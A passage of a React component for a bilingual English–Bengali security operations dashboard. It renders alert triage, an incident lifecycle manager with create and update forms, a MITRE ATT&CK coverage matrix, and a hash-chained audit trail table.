                      {bn ? al.titleBn : al.titleEn}
                    </div>
                    <div className="text-[11px] font-mono text-slate-400">
                      Target: {al.targetAsset} · Events: {al.eventIds.length}
                      {al.incidentId ? ` · Linked Incident: ${al.incidentId}` : ''}
                    </div>
                    {al.triageNotes && (
                      <div className="text-xs text-slate-300 italic">Note: {al.triageNotes}</div>
                    )}
                  </div>

                  <button
                    type="button"
                    onClick={() => handleOpenAlertTriage(al)}
                    className="rounded border border-cyan-500/40 bg-cyan-500/10 px-3 py-1.5 text-xs font-semibold text-cyan-200 hover:bg-cyan-500/20 cursor-pointer shrink-0"
                  >
                    {bn ? 'ট্রায়াজ / প্রমোশন' : 'Triage / Promote'}
                  </button>
                </div>
              ))}
            </div>
          )}
        </div>
      )}

      {/* ===================================================================== */}
      {/* TAB 4: INCIDENT LIFECYCLE MANAGER                                     */}
      {/* ===================================================================== */}
      {subTab === 'incidents' && (
        <div className="space-y-4">
          <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-3">
            <div>
              <h3 className="text-sm font-bold text-slate-100">
                {bn ? 'ইনসিডেন্ট লাইফসাইকেল ম্যানেজার' : 'Incident Lifecycle Manager'}
              </h3>
              <p className="text-xs text-slate-400">
                NEW → TRIAGING → CONTAINMENT → ERADICATION → RECOVERY → POST_INCIDENT_REVIEW → CLOSED
              </p>
            </div>
            <button
              type="button"
              onClick={() => setShowIncidentForm((p) => !p)}
              className="inline-flex items-center gap-1.5 rounded-md bg-purple-500 px-3.5 py-2 text-xs font-semibold text-white hover:bg-purple-400 cursor-pointer shrink-0"
            >
              <Plus className="h-3.5 w-3.5" />
              {bn ? 'নতুন ইনসিডেন্ট খুলুন' : 'Open Standalone Incident'}
            </button>
          </div>

          {showIncidentForm && (
            <form
              onSubmit={(e) => void handleCreateIncident(e)}
              className="rounded-lg border border-purple-500/35 bg-[#0D1426] p-4 grid grid-cols-1 md:grid-cols-2 gap-3"
            >
              <div>
                <label className="block text-[11px] font-mono text-slate-400 mb-1">Title (English)</label>
                <input
                  type="text"
                  required
                  minLength={3}
                  value={incTitleEn}
                  onChange={(e) => setIncTitleEn(e.target.value)}
                  placeholder="e.g., Suspected Webroot Tampering on Ministry Portal"
                  className="w-full rounded border border-slate-700 bg-[#0A1020] px-3 py-2 text-xs text-slate-100"
                />
              </div>
              <div>
                <label className="block text-[11px] font-mono text-slate-400 mb-1">শিরোনাম (বাংলা)</label>
                <input
                  type="text"
                  value={incTitleBn}
                  onChange={(e) => setIncTitleBn(e.target.value)}
                  placeholder="মন্ত্রণালয় পোর্টালে সন্দেহজনক ওয়েবরুট পরিবর্তন"
                  className="w-full rounded border border-slate-700 bg-[#0A1020] px-3 py-2 text-xs text-slate-100"
                />
              </div>
              <div className="grid grid-cols-3 gap-2">
                <div>
                  <label className="block text-[11px] font-mono text-slate-400 mb-1">Severity</label>
                  <select
                    value={incSeverity}
                    onChange={(e) => setIncSeverity(e.target.value as SiemSeverity)}
                    className="w-full rounded border border-slate-700 bg-[#0A1020] px-2 py-2 text-xs text-slate-100 font-mono"
                  >
                    {SIEM_SEVERITY_VALUES.map((s) => (
                      <option key={s} value={s}>
                        {s}
                      </option>
                    ))}
                  </select>
                </div>
                <div>
                  <label className="block text-[11px] font-mono text-slate-400 mb-1">Priority</label>
                  <select
                    value={incPriority}
                    onChange={(e) => setIncPriority(e.target.value as IncidentPriority)}
                    className="w-full rounded border border-slate-700 bg-[#0A1020] px-2 py-2 text-xs text-slate-100 font-mono"
                  >
                    {INCIDENT_PRIORITY_VALUES.map((p) => (
                      <option key={p} value={p}>
                        {p}
                      </option>
                    ))}
                  </select>
                </div>
                <div>
                  <label className="block text-[11px] font-mono text-slate-400 mb-1">Provenance</label>
                  <select
                    value={incProvenance}
                    onChange={(e) => setIncProvenance(e.target.value as SiemProvenance)}
                    className="w-full rounded border border-slate-700 bg-[#0A1020] px-2 py-2 text-xs text-slate-100 font-mono"
                  >
                    {SIEM_PROVENANCE_VALUES.map((p) => (
                      <option key={p} value={p}>
                        {p}
                      </option>
                    ))}
                  </select>
                </div>
              </div>
              <div>
                <label className="block text-[11px] font-mono text-slate-400 mb-1">
                  Related Assets (comma-separated)
                </label>
                <input
                  type="text"
                  value={incAssetsInput}
                  onChange={(e) => setIncAssetsInput(e.target.value)}
                  placeholder="bangladesh.gov.bd, gw-cbs-prd-01"
                  className="w-full rounded border border-slate-700 bg-[#0A1020] px-3 py-2 text-xs text-slate-100 font-mono"
                />
              </div>
              <div>
                <label className="block text-[11px] font-mono text-slate-400 mb-1">
                  Initial Evidence Refs (comma-separated)
                </label>
                <input
                  type="text"
                  value={incEvidenceInput}
                  onChange={(e) => setIncEvidenceInput(e.target.value)}
                  placeholder="evt_abc123, ticket-CIRT-2026-01"
                  className="w-full rounded border border-slate-700 bg-[#0A1020] px-3 py-2 text-xs text-slate-100 font-mono"
                />
              </div>
              <div>
                <label className="block text-[11px] font-mono text-slate-400 mb-1">Analyst Notes</label>
                <input
                  type="text"
                  value={incNotesInput}
                  onChange={(e) => setIncNotesInput(e.target.value)}
                  placeholder="Initial triage findings..."
                  className="w-full rounded border border-slate-700 bg-[#0A1020] px-3 py-2 text-xs text-slate-100"
                />
              </div>
              <div className="md:col-span-2 flex justify-end gap-2 pt-2 border-t border-slate-800">
                <button
                  type="button"
                  onClick={() => setShowIncidentForm(false)}
                  className="rounded border border-slate-700 px-3 py-1.5 text-xs text-slate-300 cursor-pointer"
                >
                  {bn ? 'বাতিল' : 'Cancel'}
                </button>
                <button
                  type="submit"
                  disabled={busy}
                  className="rounded bg-purple-500 px-4 py-1.5 text-xs font-semibold text-white hover:bg-purple-400 cursor-pointer disabled:opacity-50"
                >
                  {bn ? 'ইনসিডেন্ট সংরক্ষণ করুন' : 'Create Incident'}
                </button>
              </div>
            </form>
          )}

          {selectedIncident && (
            <div className="rounded-lg border border-purple-500/40 bg-[#0D1426] p-4 space-y-3">
              <div className="flex items-start justify-between gap-2">
                <div>
                  <div className="text-xs font-mono text-purple-300">
                    {selectedIncident.id} · Current: {selectedIncident.status}
                  </div>
                  <div className="text-sm font-bold text-slate-100">
                    {bn && selectedIncident.titleBn ? selectedIncident.titleBn : selectedIncident.titleEn}
                  </div>
                </div>
                <button
                  type="button"
                  onClick={() => setSelectedIncident(null)}
                  className="text-xs text-slate-400 hover:text-slate-200 cursor-pointer"
                >
                  ✕
                </button>
              </div>

              <div className="grid grid-cols-1 md:grid-cols-3 gap-3">
                <div>
                  <label className="block text-[11px] font-mono text-slate-400 mb-1">Next Lifecycle Stage</label>
                  <select
                    value={incEditStatus}
                    onChange={(e) => setIncEditStatus(e.target.value as IncidentStatus)}
                    className="w-full rounded border border-slate-700 bg-[#0A1020] px-2.5 py-2 text-xs text-slate-100 font-mono"
                  >
                    <option value={selectedIncident.status}>{selectedIncident.status} (Keep Stage)</option>
                    {ALLOWED_INCIDENT_TRANSITIONS[selectedIncident.status].map((st) => (
                      <option key={st} value={st}>
                        {selectedIncident.status} → {st}
                      </option>
                    ))}
                  </select>
                </div>
                <div>
                  <label className="block text-[11px] font-mono text-slate-400 mb-1">Priority</label>
                  <select
                    value={incEditPriority}
                    onChange={(e) => setIncEditPriority(e.target.value as IncidentPriority)}
                    className="w-full rounded border border-slate-700 bg-[#0A1020] px-2.5 py-2 text-xs text-slate-100 font-mono"
                  >
                    {INCIDENT_PRIORITY_VALUES.map((p) => (
                      <option key={p} value={p}>
                        {p}
                      </option>
                    ))}
                  </select>
                </div>
                <div>
                  <label className="block text-[11px] font-mono text-slate-400 mb-1">Attach Evidence Ref</label>
                  <input
                    type="text"
                    value={incEditNewEvidence}
                    onChange={(e) => setIncEditNewEvidence(e.target.value)}
                    placeholder="e.g., sha256:9f82a... or pcap-01"
                    className="w-full rounded border border-slate-700 bg-[#0A1020] px-2.5 py-2 text-xs text-slate-100 font-mono"
                  />
                </div>
              </div>

              <div>
                <label className="block text-[11px] font-mono text-slate-400 mb-1">Analyst Investigation Notes</label>
                <textarea
                  rows={2}
                  value={incEditNotes}
                  onChange={(e) => setIncEditNotes(e.target.value)}
                  className="w-full rounded border border-slate-700 bg-[#0A1020] p-2.5 text-xs text-slate-100"
                />
              </div>

              <div>
                <label className="block text-[11px] font-mono text-slate-400 mb-1">
                  Post-Incident Closure Summary {incEditStatus === 'CLOSED' && <span className="text-amber-300">(REQUIRED ≥ 8 chars)</span>}
                </label>
                <textarea
                  rows={2}
                  value={incEditSummary}
                  onChange={(e) => setIncEditSummary(e.target.value)}
                  placeholder={bn ? 'রুট কজ, কনটেইনমেন্ট ও পুনরুদ্ধার সারাংশ লিখুন...' : 'Document root cause, containment, and recovery verification...'}
                  className="w-full rounded border border-slate-700 bg-[#0A1020] p-2.5 text-xs text-slate-100"
                />
              </div>

              <div className="flex justify-end gap-2">
                <button
                  type="button"
                  onClick={() => setSelectedIncident(null)}
                  className="rounded border border-slate-700 px-3 py-1.5 text-xs text-slate-300 cursor-pointer"
                >
                  {bn ? 'বাতিল' : 'Cancel'}
                </button>
                <button
                  type="button"
                  disabled={busy}
                  onClick={() => void handleUpdateIncident()}
                  className="rounded bg-emerald-500 px-4 py-1.5 text-xs font-semibold text-slate-950 hover:bg-emerald-400 cursor-pointer disabled:opacity-50"
                >
                  {bn ? 'হালনাগাদ ও অডিট করুন' : 'Update Incident'}
                </button>
              </div>
            </div>
          )}

          {incidents.length === 0 ? (
            <div className="rounded-lg border border-dashed border-slate-700 bg-[#0D1426]/60 p-8 text-center text-xs text-slate-400">
              {bn
                ? 'কোনো ইনসিডেন্ট নেই। অ্যালার্ট ওয়ার্কবেঞ্চ থেকে প্রমোট করুন অথবা নতুন ইনসিডেন্ট খুলুন।'
                : 'No incidents recorded yet. Promote an alert from the Alerts Workbench or open a standalone incident.'}
            </div>
          ) : (
            <div className="space-y-3">
              {incidents.map((inc) => (
                <div key={inc.id} className="rounded-lg border border-slate-800 bg-[#0D1426] p-4 space-y-2.5">
                  <div className="flex flex-col md:flex-row md:items-start justify-between gap-3">
                    <div className="space-y-1">
                      <div className="flex items-center gap-2 flex-wrap">
                        <span className="rounded bg-slate-800 border border-slate-700 px-1.5 py-0.5 text-[10px] font-mono font-bold text-slate-200">
                          {inc.priority}
                        </span>
                        <span className={`rounded border px-1.5 py-0.5 text-[10px] font-mono font-bold ${SEVERITY_BADGE[inc.severity]}`}>
                          {inc.severity}
                        </span>
                        <span className={`rounded border px-1.5 py-0.5 text-[10px] font-mono font-semibold ${INCIDENT_STATUS_BADGE[inc.status]}`}>
                          {inc.status}
                        </span>
                        <span className="text-[10px] font-mono text-slate-500">{inc.id} · {inc.provenance}</span>
                      </div>
                      <div className="text-sm font-bold text-slate-100">
                        {bn && inc.titleBn ? inc.titleBn : inc.titleEn}
                      </div>
                    </div>

                    {inc.status !== 'CLOSED' ? (
                      <button
                        type="button"
                        onClick={() => handleOpenIncidentEditor(inc)}
                        className="rounded border border-purple-500/40 bg-purple-500/15 px-3 py-1.5 text-xs font-semibold text-purple-200 hover:bg-purple-500/25 cursor-pointer shrink-0"
                      >
                        {bn ? 'লাইফসাইকেল আপডেট' : 'Advance Lifecycle'}
                      </button>
                    ) : (
                      <span className="inline-flex items-center gap-1 text-[11px] font-mono text-emerald-400">
                        <ShieldCheck className="h-3.5 w-3.5" />
                        CLOSED
                      </span>
                    )}
                  </div>

                  <div className="grid grid-cols-1 md:grid-cols-3 gap-2 text-[11px] font-mono">
                    <div className="rounded bg-[#0A1020] border border-slate-800 px-2.5 py-1.5">
                      <span className="text-slate-500">Linked Alerts: </span>
                      <span className="text-slate-200">{inc.linkedAlertIds.length > 0 ? inc.linkedAlertIds.join(', ') : 'None'}</span>
                    </div>
                    <div className="rounded bg-[#0A1020] border border-slate-800 px-2.5 py-1.5">
                      <span className="text-slate-500">Assets: </span>
                      <span className="text-slate-200">{inc.relatedAssets.length > 0 ? inc.relatedAssets.join(', ') : 'None'}</span>
                    </div>
                    <div className="rounded bg-[#0A1020] border border-slate-800 px-2.5 py-1.5">
                      <span className="text-slate-500">Evidence Refs: </span>
                      <span className="text-slate-200">{inc.evidenceRefs.length}</span>
                    </div>
                  </div>

                  {inc.analystNotes && (
                    <div className="text-xs text-slate-300">
                      <span className="font-mono text-[10px] text-slate-500 uppercase mr-1.5">Notes:</span>
                      {inc.analystNotes}
                    </div>
                  )}

                  {inc.postIncidentSummary && (
                    <div className="rounded border border-emerald-500/30 bg-emerald-950/20 px-3 py-2 text-xs text-emerald-200">
                      <span className="font-mono text-[10px] text-emerald-400 uppercase mr-1.5">
                        Post-Incident Summary:
                      </span>
                      {inc.postIncidentSummary}
                    </div>
                  )}
                </div>
              ))}
            </div>
          )}
        </div>
      )}

      {/* ===================================================================== */}
      {/* TAB 5: MITRE ATT&CK COVERAGE & TAMPER-EVIDENT WORM AUDIT TRAIL       */}
      {/* ===================================================================== */}
      {subTab === 'mitre' && (
        <div className="space-y-5">
          <div className="rounded-lg border border-cyan-500/30 bg-[#0D1426] p-4 space-y-4">
            <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-2">
              <div>
                <h3 className="text-sm font-bold text-slate-100">
                  {bn ? 'MITRE ATT&CK ট্যাকটিক ও টেকনিক কভারেজ ম্যাট্রিক্স' : 'MITRE ATT&CK Tactic & Technique Coverage Matrix'}
                </h3>
                <p className="text-xs text-slate-400">
                  {bn
                    ? 'সক্রিয় রুল, কোরিলেটেড অ্যালার্ট এবং OCSF-1.1 ইভেন্ট থেকে রিয়েল-টাইম কভারেজ। প্রোভেন্যান্স: REAL'
                    : 'Live server-computed coverage across baseline detection rules, active alerts, and OCSF-1.1 telemetry events. Provenance: REAL'}
                </p>
              </div>
              {mitreCoverage && (
                <div className="flex items-center gap-2 text-[11px] font-mono">
                  <span className="rounded bg-emerald-500/15 border border-emerald-500/40 px-2 py-1 text-emerald-300">
                    DETECTED: {mitreCoverage.summary.detectedTechniquesCount}/{mitreCoverage.summary.totalMappedTechniques}
                  </span>
                  <span className="rounded bg-slate-800 border border-slate-700 px-2 py-1 text-slate-300">
                    EVENTS MATCHED: {mitreCoverage.summary.totalEventsMatched}
                  </span>
                </div>
              )}
            </div>

            {!mitreCoverage || mitreCoverage.techniques.length === 0 ? (
              <div className="py-6 text-center text-xs text-slate-500">
                {bn ? 'MITRE ATT&CK ম্যাট্রিক্স ডেটা উপলব্ধ নয়।' : 'No MITRE ATT&CK technique telemetry loaded yet.'}
              </div>
            ) : (
              <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 gap-3">
                {mitreCoverage.techniques.map((tech) => (
                  <div
                    key={tech.techniqueId}
                    className={`rounded-md border p-3.5 space-y-2 ${
                      tech.coverageStatus === 'DETECTED'
                        ? 'border-rose-500/40 bg-[#10182E]'
                        : 'border-slate-800 bg-[#0A1020]'
                    }`}
                  >
                    <div className="flex items-center justify-between gap-2">
                      <span className="text-xs font-mono font-bold text-cyan-300">{tech.techniqueId}</span>
                      <span
                        className={`rounded border px-1.5 py-0.5 text-[10px] font-mono font-semibold ${
                          tech.coverageStatus === 'DETECTED'
                            ? 'bg-rose-500/15 text-rose-300 border-rose-500/40'
                            : 'bg-slate-800 text-slate-300 border-slate-700'
                        }`}
                      >
                        {tech.coverageStatus}
                      </span>
                    </div>
                    <div className="text-xs font-semibold text-slate-200">{tech.tactic}</div>
                    <div className="text-[11px] text-slate-400 line-clamp-2">
                      {tech.ruleTitles.join(' · ') || 'Observed in telemetry'}
                    </div>
                    <div className="flex items-center justify-between text-[10px] font-mono pt-1 border-t border-slate-800/80 text-slate-400">
                      <span>Active Alerts: <strong className="text-rose-300">{tech.activeAlertCount}</strong></span>
                      <span>Events: <strong className="text-cyan-300">{tech.matchedEventCount}</strong></span>
                      <span className={`rounded border px-1 ${SEVERITY_BADGE[tech.maxSeverity]}`}>{tech.maxSeverity}</span>
                    </div>
                  </div>
                ))}
              </div>
            )}
          </div>

          {/* WORM Audit Chain Verification Ledger */}
          <div className="rounded-lg border border-slate-800 bg-[#0D1426] p-4 space-y-3">
            <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-2">
              <div className="flex items-center gap-2">
                <FileCheck2 className="h-4 w-4 text-emerald-400" />
                <h3 className="text-sm font-bold text-slate-100">
                  {bn ? 'SOC অপরিবর্তনীয় WORM SHA-256 অডিট চেইন' : 'Immutable SOC WORM SHA-256 Audit Chain'}
                </h3>
              </div>
              {auditTrail && (
                <span
                  className={`rounded border px-2.5 py-1 text-[11px] font-mono font-semibold ${
                    auditTrail.chainVerification.status === 'VERIFIED'
                      ? 'bg-emerald-500/15 text-emerald-300 border-emerald-500/40'
                      : 'bg-rose-500/20 text-rose-300 border-rose-500/50'
                  }`}
                >
                  CHAIN: {auditTrail.chainVerification.status} ({auditTrail.chainVerification.checkedCount} entries)
                </span>
              )}
            </div>

            {!auditTrail || auditTrail.logs.length === 0 ? (
              <div className="py-6 text-center text-xs text-slate-500">
                {bn ? 'এই টেন্যান্টের জন্য এখনো কোনো SOC অডিট রেকর্ড তৈরি হয়নি।' : 'No SOC WORM audit entries recorded for this tenant yet.'}
              </div>
            ) : (
              <div className="overflow-x-auto">
                <table className="w-full text-left text-xs">
                  <thead className="border-b border-slate-800 text-[10px] font-mono uppercase text-slate-400">
                    <tr>
                      <th className="py-2 pr-3">Seq</th>
                      <th className="py-2 pr-3">Action / Target</th>
                      <th className="py-2 pr-3">Actor</th>
                      <th className="py-2 pr-3">Summary</th>
                      <th className="py-2">SHA-256 Chain</th>
                    </tr>
                  </thead>
                  <tbody className="divide-y divide-slate-800/70">
                    {auditTrail.logs.slice(0, 25).map((entry) => (
                      <tr key={entry.id} className="hover:bg-slate-900/40 align-top">
                        <td className="py-2 pr-3 font-mono text-cyan-300">#{entry.sequence}</td>
                        <td className="py-2 pr-3 font-mono">
                          <div className="text-slate-200">{entry.action}</div>
                          <div className="text-[10px] text-slate-500">{entry.targetType}:{entry.targetId}</div>
                        </td>
                        <td className="py-2 pr-3 font-mono text-[11px] text-slate-300">
                          <div>{entry.actorUid}</div>
                          <div className="text-[10px] text-slate-500">{entry.actorRole}</div>
                        </td>
                        <td className="py-2 pr-3 text-slate-300 max-w-md">{entry.summary}</td>
                        <td className="py-2 font-mono text-[10px] text-slate-400 whitespace-nowrap">
                          <div>hash:{entry.entryHash.slice(0, 12)}…</div>
                          <div className="text-slate-500">prev:{entry.prevHash.slice(0, 12)}…</div>
                        </td>
                      </tr>
                    ))}
                  </tbody>
                </table>
              </div>
            )}
          </div>
        </div>
      )}
    </div>
  );
};
